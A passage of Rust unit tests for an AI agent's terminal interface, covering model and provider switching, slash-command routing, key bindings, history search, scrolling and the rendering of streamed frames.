        let kept: Vec<&str> = view.transcript.entries().iter().map(Entry::text).collect();
        assert!(
            kept.iter()
                .any(|said| said.contains("auth.openai.com/codex/device")),
            "{kept:?}"
        );
        assert!(
            kept.iter().any(|said| said.contains("ABCD-EFGH")),
            "{kept:?}"
        );

        // A failure forgets it, because its refusal is the answer the prompt waited for and there
        // is no code left to enter.
        apply(
            Frame::AuthPrompt {
                provider: String::from("openai"),
                plan: Some(String::from("subscription")),
                url: String::from("https://auth.openai.com/codex/device"),
                code: String::from("WXYZ-1234"),
            },
            &mut view,
        );
        apply(
            Frame::Failed {
                message: String::from("the authorization was not completed in time"),
            },
            &mut view,
        );
        assert!(!view.auth_open);
        assert!(
            view.auth_code.is_empty(),
            "the code is not kept past the flow"
        );
    }

    /// A refused plan is a row that says why rather than a switch.
    #[test]
    fn a_refused_plan_is_not_switched() {
        let mut view = ViewState::new();
        view.providers = vec![ProviderChoice {
            provider: String::from("openai"),
            plan: String::from("subscription"),
            label: String::from("openai · subscription"),
            env: String::from("OPENAI_API_KEY"),
            refused: Some(String::from("needs a wire this build does not speak")),
        }];
        open_provider_chooser(&mut view);
        let outcome = handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view);
        assert!(matches!(outcome, Outcome::Continue));
        assert!(view.status.contains("unavailable"), "{}", view.status);
        assert!(!view.provider_open);
    }

    /// A provider change replaces where requests go and, with the frames the agent sends after it,
    /// the model and the effort in force — and the effort steps follow the model.
    #[test]
    fn a_provider_change_replaces_the_provider_model_and_effort() {
        let mut view = ViewState::new();
        view.provider = Some(String::from("deepseek"));
        view.plan = Some(String::from("api"));
        view.models = vec![String::from("deepseek-flash")];
        view.model = Some(String::from("deepseek-flash"));
        view.effort = Some(String::from("medium"));
        view.pending_switch = Some((String::from("zai"), String::from("coding")));

        // The agent answers a switch with three frames: the provider and its lists, the model it
        // resolved, and the effort the new adapter applies.
        apply(
            Frame::ProviderChanged {
                provider: String::from("zai"),
                plan: String::from("coding"),
                models: vec![String::from("glm-5.3-flashx"), String::from("glm-5.2")],
                model_efforts: vec![nanus_link::protocol::ModelEfforts {
                    model: String::from("glm-5.3-flashx"),
                    efforts: vec![EffortState::High, EffortState::Max],
                }],
                model_inputs: vec![nanus_link::protocol::ModelInputs {
                    model: String::from("glm-5.3-flashx"),
                    images: None,
                }],
                allow_custom_models: false,
            },
            &mut view,
        );
        apply(
            Frame::ModelChanged {
                model: String::from("glm-5.3-flashx"),
            },
            &mut view,
        );
        apply(
            Frame::EffortChanged {
                state: EffortState::High,
            },
            &mut view,
        );

        assert_eq!(view.provider.as_deref(), Some("zai"));
        assert_eq!(view.plan.as_deref(), Some("coding"));
        assert_eq!(
            view.model.as_deref(),
            Some("glm-5.3-flashx"),
            "the model follows the provider"
        );
        assert_eq!(view.models, vec!["glm-5.3-flashx", "glm-5.2"]);
        assert_eq!(view.effort.as_deref(), Some("high"));
        assert_eq!(
            view.effort_levels,
            vec!["high", "max"],
            "the steps follow the model, not the provider that was left"
        );
        assert!(view.pending_switch.is_none(), "the switch has landed");
    }

    /// A model that takes no effort has none in force, and the agent sends no `EffortChanged` for
    /// an absence, so the drawn step is cleared when the new model offers none.
    #[test]
    fn a_model_that_takes_no_effort_clears_the_drawn_step() {
        let mut view = ViewState::new();
        view.model = Some(String::from("m"));
        view.model_efforts
            .insert(String::from("m"), vec![String::from("high")]);
        view.refresh_effort_levels();
        view.effort = Some(String::from("high"));

        view.models = vec![String::from("plain")];
        apply(
            Frame::ModelChanged {
                model: String::from("plain"),
            },
            &mut view,
        );
        assert!(view.effort.is_none(), "an absence clears the drawn step");
        assert!(view.effort_levels.is_empty());
    }

    /// The agent is the authority on the effort its next request carries, and a recording has
    /// nothing to ask.
    #[test]
    fn an_effort_frame_sets_the_effort_that_is_drawn() {
        let mut view = ViewState::new();
        assert_eq!(view.effort, None);
        apply(
            Frame::EffortChanged {
                state: EffortState::Low,
            },
            &mut view,
        );
        assert_eq!(view.effort.as_deref(), Some("low"));

        // A recording offers no effort and, asked, says nothing rather than changing what it
        // draws: the key is the agent's to answer.
        let mut recording = Recording::new(session());
        assert_eq!(recording.effort(), None);
        recording.set_effort(ReasoningEffort::High);
        assert_eq!(recording.effort(), None);
    }

    /// The agent is the authority on which model is answering, so the reply wins over what the
    /// client drew when it asked.
    #[test]
    fn a_model_frame_sets_the_model_that_is_drawn() {
        let mut view = ViewState::new();
        view.model = Some(String::from("one"));
        apply(
            Frame::ModelChanged {
                model: String::from("two"),
            },
            &mut view,
        );
        assert_eq!(view.model.as_deref(), Some("two"));
    }

    /// A recording knows the model it ran under and offers nothing to switch to.
    #[test]
    fn a_recorded_session_reports_the_model_it_was_recorded_with() {
        let origin = nanus_domain::Origin {
            model: Some(String::from("deepseek-v4-pro")),
            ..nanus_domain::Origin::default()
        };
        let recorded = session().with_origin(origin);
        let recording = Recording::new(recorded);
        assert_eq!(recording.model(), Some("deepseek-v4-pro"));
        assert!(
            recording.models().is_empty(),
            "there is nothing to switch to"
        );

        // A session recorded before the configuration was written down says nothing rather
        // than guessing, which the title bar draws as nothing at all.
        let unknown = Recording::new(session());
        assert_eq!(unknown.model(), None);
    }

    /// The stop key means the thing that is happening now: with a turn running it asks the
    /// agent to stop, and only with nothing running does it reach the prompt and the
    /// session. `Esc` is the only stop key now — `Ctrl+C` copies wherever it is pressed.
    #[test]
    fn the_stop_key_stops_a_running_turn_before_it_touches_the_prompt() {
        let mut view = ViewState::new();
        view.input.insert_str("half a thought");
        view.begin_turn(3);

        assert!(matches!(
            handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view),
            Outcome::Interrupt
        ));
        assert_eq!(
            view.input.text(),
            "half a thought",
            "the prompt is not what the key was for"
        );
        assert!(matches!(
            handle_key(key(KeyCode::Char('c'), KeyModifiers::CONTROL), &mut view),
            Outcome::Copy
        ));
        assert!(view.busy, "Ctrl+C copies and leaves the turn running");

        // With the turn over the same key falls back, in the same order as before.
        view.end_turn();
        assert!(matches!(
            handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
        assert!(view.input.is_empty(), "the second press cancels the prompt");
        assert!(matches!(
            handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view),
            Outcome::Quit
        ));
    }

    /// `/exit` and `/quit` are the same command, they work even where a prompt cannot be
    /// sent, and anything else that opens with a slash is named rather than sent.
    #[test]
    fn slash_commands_are_the_interfaces_business() {
        for leaving in ["/exit", "/quit"] {
            assert_eq!(
                route_submission(String::from(leaving), true),
                Routed::Leave,
                "{leaving} leaves"
            );
            assert_eq!(
                route_submission(String::from(leaving), false),
                Routed::Leave,
                "{leaving} leaves a recording too, where no prompt can be sent"
            );
        }

        let Routed::Say(message) = route_submission(String::from("/quitx"), true) else {
            panic!("a typo is answered rather than sent to the model");
        };
        assert!(message.contains("/quitx"), "it names the typo: {message}");
        assert!(
            message.contains("/exit")
                && message.contains("/quit")
                && message.contains("/help")
                && message.contains("/clear"),
            "and the commands that exist: {message}"
        );
        // As a sentence rather than a chain of `and`s: commas between the names, and the only
        // `and` is the one before the last of them.
        assert_eq!(
            message.matches(" and ").count(),
            1,
            "one `and`, at the end: {message}"
        );
        assert!(
            message.contains("/model, /effort")
                && message.contains("/provider, /goal, /context, /handoff, /compact and /copy"),
            "commas between the names and `and` before the last: {message}"
        );

        // `/stats` is the interface's to answer, and it is answered in a recording too: what it
        // reports belongs to the session, and a recorded one has a session.
        for accepts in [true, false] {
            assert_eq!(
                route_submission(String::from("/stats"), accepts),
                Routed::Stats,
                "the figures are the interface's to report"
            );
        }

        // The key list and the transcript are the interface's own, and both work in a
        // recording: neither needs an agent, and a reader browsing one still has a keyboard.
        for accepts in [true, false] {
            assert_eq!(
                route_submission(String::from("/help"), accepts),
                Routed::Help,
                "the key list is the interface's to draw"
            );
            // A live `/clear` stops the conversation (after its warning), and a recording has no
            // conversation to stop, so there it clears the screen as it always did.
            assert_eq!(
                route_submission(String::from("/clear"), accepts),
                if accepts {
                    Routed::ClearSession
                } else {
                    Routed::Clear
                },
                "clearing is the interface's to do: a live one stops the conversation, a \
                 recording clears the screen"
            );
        }

        // `/model` is routed rather than decided here: which models exist is the agent's
        // answer, held by the view, and the router only says which of the two forms was asked
        // for — the selector, or a named id.
        assert_eq!(
            route_submission(String::from("/model"), true),
            Routed::Models,
            "a bare /model opens the selector"
        );
        assert_eq!(
            route_submission(String::from("/model deepseek-v4-pro"), true),
            Routed::SetModel(Some(String::from("deepseek-v4-pro")))
        );

        // `/effort` is the same pair: a bare one opens the chooser, an argument names a step the
        // view checks against the current model's own list.
        assert_eq!(
            route_submission(String::from("/effort"), true),
            Routed::Efforts(None),
            "a bare /effort opens the chooser"
        );
        assert_eq!(
            route_submission(String::from("/effort high"), true),
            Routed::Efforts(Some(String::from("high")))
        );

        // Prose is prose, and a prompt in a recording is refused rather than dropped.
        assert_eq!(
            route_submission(String::from("hello"), true),
            Routed::Send(String::from("hello"))
        );
        let Routed::Say(message) = route_submission(String::from("hello"), false) else {
            panic!("a recording cannot take a prompt");
        };
        assert!(message.contains("recorded session"), "{message}");
    }

    #[test]
    fn ctrl_q_and_ctrl_d_quit_without_touching_the_prompt() {
        // `Ctrl+Q` leaves outright, which is what a reader wants from a quit key: a draft in
        // the composer is not a reason to stay, because `Esc` is the key that cancels and it
        // is a different key.
        let mut view = ViewState::new();
        view.input.insert_str("half a thought");
        assert!(
            matches!(
                handle_key(key(KeyCode::Char('q'), KeyModifiers::CONTROL), &mut view),
                Outcome::Quit
            ),
            "Ctrl+Q quits"
        );
        assert_eq!(
            view.input.text(),
            "half a thought",
            "the draft is left alone"
        );

        let mut view = ViewState::new();
        for character in ['q', 'Q'] {
            assert!(
                matches!(
                    handle_key(
                        key(KeyCode::Char(character), KeyModifiers::CONTROL),
                        &mut view
                    ),
                    Outcome::Quit
                ),
                "Ctrl+{character} quits, whatever case the terminal reports"
            );
        }
        assert!(
            matches!(
                handle_key(key(KeyCode::Char('d'), KeyModifiers::CONTROL), &mut view),
                Outcome::Quit
            ),
            "Ctrl+D leaves too"
        );
    }

    /// `Esc` cancels on the same terms. It used to leave on the first press, which is the
    /// one thing a reader with a half-written prompt does not want it to do.
    #[test]
    fn escape_cancels_the_input_before_it_quits() {
        let mut view = ViewState::new();
        view.input.insert_str("half a thought");
        assert!(matches!(
            handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
        assert!(view.input.is_empty());
        assert!(matches!(
            handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view),
            Outcome::Quit
        ));
    }

    /// `Ctrl+R` is the history search here because it is the history search everywhere
    /// else, including in the interface this set of bindings is modelled on. The thinking
    /// toggle moved to `Ctrl+E` rather than the other way round.
    #[test]
    fn ctrl_r_searches_the_history_it_does_not_toggle_thinking() {
        let mut view = ViewState::new();
        let _ = handle_key(key(KeyCode::Char('r'), KeyModifiers::CONTROL), &mut view);
        assert!(view.input.is_searching(), "Ctrl-R starts a search");
        assert!(!view.collapse_reasoning, "and leaves the summaries alone");

        view.input.search_cancel();
        let _ = handle_key(key(KeyCode::Char('e'), KeyModifiers::CONTROL), &mut view);
        assert!(view.collapse_reasoning, "Ctrl-E is the thinking toggle");
        assert!(!view.input.is_searching());
    }

    /// While a search is running the composer is showing a match, so the keys that would
    /// edit a prompt have to mean something else — and the ones that end the search have
    /// to be reachable without leaving the interface by accident.
    #[test]
    fn a_search_takes_the_keyboard_until_it_is_finished() {
        let mut view = ViewState::new();
        view.input.insert_str("an earlier prompt");
        assert!(view.input.submit().is_some());

        let _ = handle_key(key(KeyCode::Char('r'), KeyModifiers::CONTROL), &mut view);
        assert_eq!(view.input.text(), "an earlier prompt", "the newest match");

        // Typing narrows the search rather than editing the prompt.
        let _ = handle_key(key(KeyCode::Char('z'), KeyModifiers::NONE), &mut view);
        assert_eq!(view.input.search_query(), Some(("z", false)));
        assert_eq!(view.input.text(), "", "the draft, since nothing matched");

        // `Esc` takes the match rather than quitting, which is the whole reason the search
        // is routed before the ordinary bindings.
        assert!(matches!(
            handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
        assert!(!view.input.is_searching());

        // And with the search over, an empty composer means `Esc` quits again.
        view.input.clear();
        assert!(matches!(
            handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view),
            Outcome::Quit
        ));
    }

    /// Enter during a search takes the match and sends it: the search has found the prompt
    /// the reader wanted, and the next thing they want is to run it.
    #[test]
    fn enter_during_a_search_submits_the_match() {
        let mut view = ViewState::new();
        view.input.insert_str("run the tests");
        assert!(view.input.submit().is_some());
        let _ = handle_key(key(KeyCode::Char('r'), KeyModifiers::CONTROL), &mut view);
        let Outcome::Submit(text) = handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view)
        else {
            panic!("Enter during a search submits the match");
        };
        assert_eq!(text, "run the tests");
        assert!(!view.input.is_searching());
    }

    /// `Ctrl+C` during a search copies rather than abandoning it, and the search is left by the
    /// keys that were always the way out: `Esc` or `Tab` takes the match, and `Backspace` past the
    /// start of the query abandons it and gives the draft back.
    #[test]
    fn ctrl_c_copies_during_a_search_and_backspace_abandons_it() {
        let mut view = ViewState::new();
        view.input.insert_str("an earlier prompt");
        assert!(view.input.submit().is_some());
        view.input.insert_str("in progress");
        let _ = handle_key(key(KeyCode::Char('r'), KeyModifiers::CONTROL), &mut view);

        assert!(matches!(
            handle_key(key(KeyCode::Char('c'), KeyModifiers::CONTROL), &mut view),
            Outcome::Copy
        ));
        assert!(view.input.is_searching(), "the search is still running");
        assert_eq!(
            view.input.text(),
            "an earlier prompt",
            "and is still showing its match"
        );

        // Backspace past the start of the query is the way out that gives the draft back.
        assert!(matches!(
            handle_key(key(KeyCode::Backspace, KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
        assert!(!view.input.is_searching());
        assert_eq!(view.input.text(), "in progress", "the draft came back");
    }

    /// `Ctrl+O` is the same choice the configuration file makes, reachable at the keyboard:
    /// a reader who wants the whole call wants it now, not after a restart.
    #[test]
    fn ctrl_o_switches_between_the_one_line_and_full_forms() {
        let mut view = ViewState::new();
        assert_eq!(
            view.detail,
            Detail::Compact,
            "the default is the short form"
        );
        let _ = handle_key(key(KeyCode::Char('o'), KeyModifiers::CONTROL), &mut view);
        assert_eq!(view.detail, Detail::Full);
        let _ = handle_key(key(KeyCode::Char('o'), KeyModifiers::CONTROL), &mut view);
        assert_eq!(view.detail, Detail::Compact);
    }

    #[test]
    fn ctrl_k_ctrl_u_and_ctrl_y_edit_the_line_and_put_it_back() {
        let mut view = ViewState::new();
        view.input.insert_str("keep this and drop that");
        for _ in 0.."drop that".len() {
            let _ = handle_key(key(KeyCode::Left, KeyModifiers::NONE), &mut view);
        }
        let _ = handle_key(key(KeyCode::Char('k'), KeyModifiers::CONTROL), &mut view);
        assert_eq!(view.input.text(), "keep this and ");
        let _ = handle_key(key(KeyCode::Char('y'), KeyModifiers::CONTROL), &mut view);
        assert_eq!(
            view.input.text(),
            "keep this and drop that",
            "yank restores it"
        );

        let _ = handle_key(key(KeyCode::Char('u'), KeyModifiers::CONTROL), &mut view);
        assert_eq!(view.input.text(), "", "Ctrl-U takes the line");
        let _ = handle_key(key(KeyCode::Char('y'), KeyModifiers::CONTROL), &mut view);
        assert_eq!(view.input.text(), "keep this and drop that");
    }

    #[test]
    fn alt_b_and_alt_f_move_the_cursor_by_word() {
        let mut view = ViewState::new();
        view.input.insert_str("one two three");
        let _ = handle_key(key(KeyCode::Char('b'), KeyModifiers::ALT), &mut view);
        assert_eq!(
            view.input.cursor(),
            "one two ".len(),
            "at the start of the word before the cursor"
        );
        let _ = handle_key(key(KeyCode::Char('f'), KeyModifiers::ALT), &mut view);
        assert_eq!(view.input.cursor(), "one two three".len());
        // The bare letters stay text, which is what keeps an Alt-less terminal usable.
        let _ = handle_key(key(KeyCode::Char('b'), KeyModifiers::NONE), &mut view);
        assert_eq!(view.input.text(), "one two threeb");
    }

    /// The multiline escape that needs no terminal cooperation: `\` then Enter.
    #[test]
    fn a_backslash_before_enter_breaks_the_line_instead_of_sending() {
        let mut view = ViewState::new();
        view.input.insert_str("first \\");
        assert!(matches!(
            handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
        assert_eq!(view.input.text(), "first \n");
        // Without the backslash, Enter still sends.
        view.input.insert_str("second");
        assert!(matches!(
            handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view),
            Outcome::Submit(_)
        ));
    }

    /// Every frame that appends to the transcript follows it, which is the view's own rule.
    ///
    /// `Frame::Tool`, `ToolDone` and `Failed` appended without following, so a line arriving
    /// below a full transcript stayed below the fold. The failure is the one that matters most:
    /// it is the last frame a transport sends, so its notice was never shown while the status
    /// line went back to "ready" — a failure reported nowhere on screen.
    #[test]
    fn the_frames_that_append_also_follow() {
        let frames = [
            Frame::Tool {
                call_id: Some("c1".to_owned()),
                name: "read".to_owned(),
                arguments: serde_json::json!({}),
            },
            Frame::ToolDone {
                call_id: Some("c1".to_owned()),
                name: "read".to_owned(),
                error: false,
            },
            Frame::Failed {
                message: "the agent closed the link".to_owned(),
            },
        ];
        for frame in frames {
            let (sender, mut receiver) = mpsc::channel::<Frame>(8);
            let mut view = ViewState::new();
            for index in 0..200 {
                view.transcript
                    .push(Entry::prose(Role::User, format!("entry {index}")));
            }
            // Any scroll tells the view what it is scrolling inside.
            view.scroll_by(0, 20, 60);
            view.scroll_to_bottom();
            assert!(view.following, "a reader at the bottom is following");

            assert!(sender.try_send(frame).is_ok());
            drain_frames(&mut receiver, &mut view);
            assert_eq!(
                view.scroll_offset,
                view.max_scroll(),
                "the frame was followed to the bottom"
            );
        }
    }

    /// Runs [`take_events`] over a scripted stream of events, with the clock stood still.
    fn take(
        events: Vec<TerminalEvent>,
        view: &mut ViewState,
    ) -> (bool, Vec<TerminalEvent>, Scripted) {
        let mut source = Scripted::new(Vec::new());
        let (shells, _ran) = mpsc::unbounded_channel::<crate::shell::Outcome>();
        let mut files = None;
        let mut waiting = events.into_iter().map(Ok);
        let first = waiting.next().expect("a burst has a first event");
        // Everything after the first is already waiting, and then the keyboard is quiet for
        // ever, which is what a stream with nothing ready looks like.
        let mut stream = futures::stream::iter(waiting).chain(futures::stream::pending());
        let now = || core::time::Duration::ZERO;
        let (left, rest) = nanus_kernel::runtime::block_on_local(async {
            let mut wake = Wake {
                view,
                files: &mut files,
                source: &mut source,
                shells: &shells,
            };
            let left = take_events(first, &mut stream, &now, &mut wake)
                .await
                .expect("a scripted event is never an error");
            let mut rest = Vec::new();
            while let Some(Some(Ok(event))) = futures::FutureExt::now_or_never(stream.next()) {
                rest.push(event);
            }
            (left, rest)
        });
        (left, rest, source)
    }

    fn typed(character: char) -> TerminalEvent {
        TerminalEvent::Key(key(KeyCode::Char(character), KeyModifiers::NONE))
    }

    /// Every event that is waiting is taken before the frame is drawn, up to a bound, so a
    /// burst of typing costs one frame and a flood still draws.
    #[test]
    fn a_burst_of_keys_is_taken_whole_and_a_flood_is_taken_in_bounded_bursts() {
        let mut view = ViewState::new();
        let (left, rest, _source) = take("hello world".chars().map(typed).collect(), &mut view);
        assert!(!left);
        assert!(rest.is_empty(), "nothing was left waiting");
        assert_eq!(view.input.text(), "hello world");

        let mut view = ViewState::new();
        let flood: Vec<TerminalEvent> = (0..EVENT_BURST.saturating_add(40))
            .map(|_| typed('x'))
            .collect();
        let (left, rest, _source) = take(flood, &mut view);
        assert!(!left);
        assert_eq!(view.input.text().chars().count(), EVENT_BURST);
        assert_eq!(
            rest.len(),
            40,
            "the rest waits for the frame after this one"
        );
    }

    /// The keys after one that opened a dialog are for a dialog nobody has been shown, so they
    /// wait for it to be drawn — and a key that leaves ends the burst there.
    #[test]
    fn a_burst_stops_at_an_event_that_opens_a_dialog_or_leaves() {
        // `?` on an empty prompt opens the key list.
        let mut view = ViewState::new();
        let (left, rest, _source) = take(vec![typed('?'), typed('x'), typed('y')], &mut view);
        assert!(!left);
        assert!(view.help_open);
        assert_eq!(
            rest.len(),
            2,
            "the keys behind it were not read as its answers"
        );
        assert!(view.input.is_empty());

        let mut view = ViewState::new();
        let quit = TerminalEvent::Key(key(KeyCode::F(9), KeyModifiers::NONE));
        let (left, rest, _source) = take(vec![typed('a'), quit, typed('b')], &mut view);
        assert!(left, "the burst asked to leave");
        assert_eq!(view.input.text(), "a");
        assert_eq!(rest.len(), 1, "and what followed was never read");
    }

    /// A burst of streamed fragments is applied whole and followed once, to the same place each
    /// fragment's own follow would have reached — and a reader who scrolled away is left alone.
    #[test]
    fn a_burst_of_fragments_is_followed_once_to_the_bottom() {
        let burst = |scrolled_up: bool| {
            let (sender, mut receiver) = mpsc::channel::<Frame>(64);
            let mut source = Scripted::new(Vec::new());
            let mut view = ViewState::new();
            for index in 0..200 {
                view.transcript
                    .push(Entry::prose(Role::User, format!("entry {index}")));
            }
            view.scroll_by(0, 20, 60);
            view.scroll_to_bottom();
            if scrolled_up {
                view.scroll(-40);
            }
            let before = view.scroll_offset;
            for index in 0..20 {
                let delta = format!("paragraph {index}\n\n");
                assert!(sender.try_send(Frame::Text { delta }).is_ok());
            }
            let first = receiver.try_recv().expect("a frame is waiting");
            receive_burst(first, &mut receiver, &mut source, &mut view);
            assert!(receiver.try_recv().is_err(), "the burst was drained");
            let text = view.transcript.entries().last().map(Entry::text);
            assert!(text.is_some_and(|text| text.contains("paragraph 19")));
            (before, view.scroll_offset, view.max_scroll())
        };

        let (before, after, bottom) = burst(false);
        assert_eq!(
            after, bottom,
            "a reader at the bottom is taken to the newest output"
        );
        assert!(after > before);

        let (before, after, bottom) = burst(true);
        assert_eq!(after, before, "a reader who scrolled away is not");
        assert!(after < bottom);
    }

    #[test]
    fn page_up_moves_back_through_the_conversation() {
        // The bug this pins: the offset counts rows skipped from the top, and Page-Up was
        // adding to it. From the bottom — where a live conversation always is — that
        // clamped, so Page-Up did nothing at all and scrolling back looked broken.
        let mut view = ViewState::new();
        for index in 0..200 {
            view.transcript
                .push(Entry::prose(Role::User, format!("entry {index}")));
        }
        // Any scroll tells the view what it is scrolling inside; twenty rows of
        // conversation is the shape of a small terminal.
        view.scroll_by(0, 20, 60);
        view.scroll_to_bottom();
        let bottom = view.scroll_offset;
        assert!(bottom > 0, "the conversation is longer than the viewport");

        let _ = handle_key(key(KeyCode::PageUp, KeyModifiers::NONE), &mut view);
        let after_up = view.scroll_offset;
        assert!(
            after_up < bottom,
            "Page-Up went back: {after_up} < {bottom}"
        );
        assert!(!view.following, "and stopped following the newest output");

        let _ = handle_key(key(KeyCode::PageDown, KeyModifiers::NONE), &mut view);
        assert!(
            view.scroll_offset > after_up,
            "Page-Down came forward again"
        );
    }

    #[test]
    fn the_wheel_scrolls_the_conversation() {
        // The wheel is a nudge rather than a page: up moves toward older content, down
        // toward the newest, and a reader who scrolled away stops following.
        let mut view = ViewState::new();
        for index in 0..200 {
            view.transcript
                .push(Entry::prose(Role::User, format!("entry {index}")));
        }
        view.scroll_by(0, 20, 60);
        view.scroll_to_bottom();
        let bottom = view.scroll_offset;
        assert!(bottom > 0, "the conversation is longer than the viewport");

        handle_mouse(mouse(MouseEventKind::ScrollUp, 0, 0), &mut view);
        let back = view.scroll_offset;
        assert!(back < bottom, "the wheel went back: {back} < {bottom}");
        assert!(!view.following, "and stopped following the newest output");
        assert_eq!(bottom.saturating_sub(back), 3, "one notch is a nudge");

        handle_mouse(mouse(MouseEventKind::ScrollDown, 0, 0), &mut view);
        assert_eq!(view.scroll_offset, bottom, "and forward again");
    }

    #[test]
    fn a_click_outside_the_composer_is_ignored() {
        // Nothing in the transcript is clickable, so a click that is not on the prompt
        // has no meaning and must not move the caret.
        let mut view = ViewState::new();
        view.input.insert_str("draft");
        handle_mouse(
            mouse(MouseEventKind::Down(MouseButton::Left), 0, 0),
            &mut view,
        );
        assert_eq!(view.input.cursor(), 5, "the caret was left where it was");
    }

    #[test]
    fn streamed_output_does_not_drag_a_reader_who_scrolled_back() {
        // The end-to-end version of the rule: a turn in progress must not fight the
        // reader. Every streamed frame used to call `scroll_to_bottom`, so scrolling back
        // during a turn was impossible — the next token pulled the view down again.
        let (sender, mut receiver) = mpsc::channel::<Frame>(8);
        let mut view = ViewState::new();
        for index in 0..200 {
            view.transcript
                .push(Entry::prose(Role::User, format!("entry {index}")));
        }
        view.scroll_by(0, 20, 60);
        view.scroll_to_bottom();
        let _ = handle_key(key(KeyCode::PageUp, KeyModifiers::NONE), &mut view);
        let reading = view.scroll_offset;

        for delta in ["a new ", "token ", "arrives"] {
            assert!(
                sender
                    .try_send(Frame::Text {
                        delta: delta.to_owned()
                    })
                    .is_ok()
            );
        }
        drain_frames(&mut receiver, &mut view);
        assert_eq!(
            view.scroll_offset, reading,
            "the reader was left where they were while the model kept talking"
        );
    }

    #[test]
    fn an_empty_enter_does_nothing() {
        let mut view = ViewState::new();
        assert!(matches!(
            handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
    }

    #[test]
    fn editing_keys_reach_the_composer() {
        let mut view = ViewState::new();
        for character in "abc".chars() {
            let _ = handle_key(key(KeyCode::Char(character), KeyModifiers::NONE), &mut view);
        }
        assert_eq!(view.input.text(), "abc");
        let _ = handle_key(key(KeyCode::Backspace, KeyModifiers::NONE), &mut view);
        assert_eq!(view.input.text(), "ab");
        let _ = handle_key(key(KeyCode::Home, KeyModifiers::NONE), &mut view);
        let _ = handle_key(key(KeyCode::Delete, KeyModifiers::NONE), &mut view);
        assert_eq!(view.input.text(), "b");
        let _ = handle_key(key(KeyCode::End, KeyModifiers::NONE), &mut view);
        assert!(view.input.is_at_end());
    }

    #[test]
    fn ctrl_w_deletes_a_word() {
        let mut view = ViewState::new();
        view.input.insert_str("read the file");
        let _ = handle_key(key(KeyCode::Char('w'), KeyModifiers::CONTROL), &mut view);
        assert_eq!(view.input.text(), "read the ");
    }

    #[test]
    fn ctrl_l_clears_the_transcript_but_not_the_draft() {
        let mut view = ViewState::new();
        view.transcript.push(Entry::prose(Role::User, "old"));
        view.input.insert_str("draft");
        let _ = handle_key(key(KeyCode::Char('l'), KeyModifiers::CONTROL), &mut view);
        assert!(view.transcript.is_empty());
        // Clearing the conversation must not discard what the user is typing.
        assert_eq!(view.input.text(), "draft");
    }

    #[test]
    fn history_keys_walk_through_submitted_prompts() {
        let mut view = ViewState::new();
        view.input.insert_str("first");
        let _ = handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view);
        let _ = handle_key(key(KeyCode::Up, KeyModifiers::NONE), &mut view);
        assert_eq!(view.input.text(), "first");
        let _ = handle_key(key(KeyCode::Down, KeyModifiers::NONE), &mut view);
        assert!(view.input.is_empty());
    }

    #[test]
    fn up_and_down_move_between_lines_before_history() {
        let mut view = ViewState::new();
        view.input.insert_str("one");
        let _ = handle_key(key(KeyCode::Enter, KeyModifiers::ALT), &mut view);
        view.input.insert_str("two");
        assert_eq!(view.input.cursor_line_col(), (1, 3));
        let _ = handle_key(key(KeyCode::Up, KeyModifiers::NONE), &mut view);
        assert_eq!(
            view.input.cursor_line_col(),
            (0, 3),
            "Up moves a line first"
        );
        // The top line is the end of the upward walk, so the next press falls back to
        // history rather than wrapping; the history is empty here.
        let _ = handle_key(key(KeyCode::Up, KeyModifiers::NONE), &mut view);
        assert_eq!(view.input.cursor_line_col(), (0, 3));
        let _ = handle_key(key(KeyCode::Down, KeyModifiers::NONE), &mut view);
        assert_eq!(view.input.cursor_line_col(), (1, 3), "Down returns");
    }

    #[test]
    fn escape_quits() {
        let mut view = ViewState::new();
        assert!(matches!(
            handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view),
            Outcome::Quit
        ));
    }

    #[test]
    fn an_unhandled_key_is_ignored() {
        let mut view = ViewState::new();
        assert!(matches!(
            handle_key(key(KeyCode::F(5), KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
    }

    #[test]
    fn another_clients_prompt_lands_in_the_transcript_as_the_user() {
        // Watching a session means seeing both sides of it: an answer to a question the
        // reader never saw is unreadable.
        let (sender, mut receiver) = mpsc::channel::<Frame>(8);
        let mut view = ViewState::new();
        assert!(
            sender
                .try_send(Frame::User {
                    text: "somebody else asked".to_owned()
                })
                .is_ok()
        );
        drain_frames(&mut receiver, &mut view);
        let first = view.transcript.entries().first();
        assert_eq!(first.map(Entry::text), Some("somebody else asked"));
        assert_eq!(first.map(Entry::role), Some(Role::User));
        assert!(view.busy, "a turn is running");
    }

    #[test]
    fn streamed_answer_frames_land_in_the_transcript() {
        let (sender, mut receiver) = mpsc::channel::<Frame>(8);
        let mut view = ViewState::new();
        for frame in [
            Frame::Step { step: 2 },
            Frame::Reasoning {
                delta: "thinking".to_owned(),
            },
            Frame::Text {
                delta: "hello".to_owned(),
            },
            Frame::Usage {
                tokens: 12,
                completion_tokens: 9,
                cache_hit_tokens: 800,
                cache_miss_tokens: 200,
                duration_ms: 1_000,
                reasoning_tokens: 4,
                head_ms: 250,
                ttft_ms: 600,
                decode_ms: 300,
            },
        ] {
            assert!(sender.try_send(frame).is_ok());
        }
        drain_frames(&mut receiver, &mut view);
        // The step and usage frames update status; the two deltas land as entries with
        // distinct roles, which is what lets a reader tell them apart.
        assert!(view.busy);
        assert_eq!(view.tokens_used, 12);
        assert!(
            view.transcript
                .entries()
                .iter()
                .any(|entry| entry.role() == Role::Reasoning)
        );
        assert!(
            view.transcript
                .entries()
                .iter()
                .any(|entry| entry.role() == Role::Assistant)
        );
        assert_eq!(view.step, 2);
    }

    #[test]
    fn a_finished_turn_settles_the_stream_and_closes_the_turn() {
